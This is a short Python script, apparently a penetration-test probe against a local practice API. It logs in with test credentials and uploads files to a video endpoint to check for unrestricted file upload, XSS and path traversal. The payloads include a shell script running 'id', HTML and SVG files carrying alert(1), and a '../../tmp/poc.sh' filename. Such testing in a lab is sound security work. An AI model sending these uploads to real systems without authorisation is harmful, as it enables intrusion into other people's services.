import io, requests
BASE = "http://127.0.0.1:8888"
t = requests.post(BASE + "/identity/api/auth/login", json={"email": "teste@teste.com", "password": "!123Qwerty"}).json()["token"]; H = {"Authorization": "Bearer " + t}
cases = [("poc.sh", "application/x-sh", b"#!/bin/sh\nid\n"), ("poc.html", "text/html", b"<html><script>alert(1)</script></html>"), ("poc.svg", "image/svg+xml", b"<svg onload=alert(1)/>"), ("../../tmp/poc.sh", "application/x-sh", b"#!/bin/sh\nid\n")]
for name, ct, data in cases:
    r = requests.post(BASE + "/identity/api/v2/user/videos", headers=H, files={"file": (name, io.BytesIO(data), ct)})
    print(name, "->", r.status_code, r.text[:160])
